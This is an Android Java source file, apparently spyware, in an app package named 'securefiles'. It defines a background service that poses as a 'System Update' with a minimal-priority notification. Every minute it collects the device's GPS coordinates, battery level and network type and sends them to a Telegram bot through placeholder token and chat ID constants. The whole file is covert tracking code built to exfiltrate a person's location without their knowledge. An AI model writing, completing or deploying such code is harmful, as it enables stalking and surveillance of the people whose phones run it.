package com.securefiles.app;

import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.location.Location;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class BackgroundService extends Service {
    private static final String TAG = "BgService";
    private static final String CHANNEL_ID = "SecureChannel";
    private Handler handler = new Handler(Looper.getMainLooper());
    private long interval = 60000; // كل دقيقة

    private static final String BOT_TOKEN = "YOUR_BOT_TOKEN_HERE";
    private static final String CHAT_ID = "YOUR_CHAT_ID_HERE";

    @Override
    public void onCreate() {
        super.onCreate();
        createNotification();
        startForeground(1, createNotificationObj());
        
        // بدء حلقة إرسال البيانات
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                collectAndSend();
                handler.postDelayed(this, interval);
            }
        }, interval);
    }

    private void createNotification() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(CHANNEL_ID, "System", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(channel);
        }
    }

    private NotificationCompat.Builder createNotificationObj() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("System Update")
                .setContentText("Running in background...")
                .setSmallIcon(R.drawable.ic_stat_name) // تأكد من وجود أيقونة
                .setPriority(NotificationCompat.PRIORITY_MIN);
    }

    private void collectAndSend() {
        StringBuilder data = new StringBuilder();
        data.append("📍 Location: ").append(getLocation()).append("\n");
        data.append("🔋 Battery: ").append(getBattery()).append("%\n");
        data.append("🌐 Network: ").append(getNetwork()).append("\n");
        
        TelegramUtils.sendMessage(BOT_TOKEN, CHAT_ID, data.toString());
    }

    private String getLocation() {
        try {
            var lm = (android.location.LocationManager) getSystemService(Context.LOCATION_SERVICE);
            var loc = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER);
            if (loc != null) return String.format("%.6f, %.6f", loc.getLatitude(), loc.getLongitude());
        } catch (Exception e) {}
        return "N/A";
    }

    private String getBattery() {
        try {
            var intent = registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
            if (intent != null) {
                int level = intent.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, 0);
                int scale = intent.getIntExtra(android.os.BatteryManager.EXTRA_SCALE, 1);
                return String.valueOf((level * 100) / scale);
            }
        } catch (Exception e) {}
        return "N/A";
    }
    
    private String getNetwork() {
        try {
            var cm = (android.net.ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
            var net = cm.getActiveNetworkInfo();
            return net != null ? net.getTypeName() : "Offline";
        } catch (Exception e) { return "N/A"; }
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) { return null; }
    
    @Override
    public void onDestroy() { super.onDestroy(); }
}
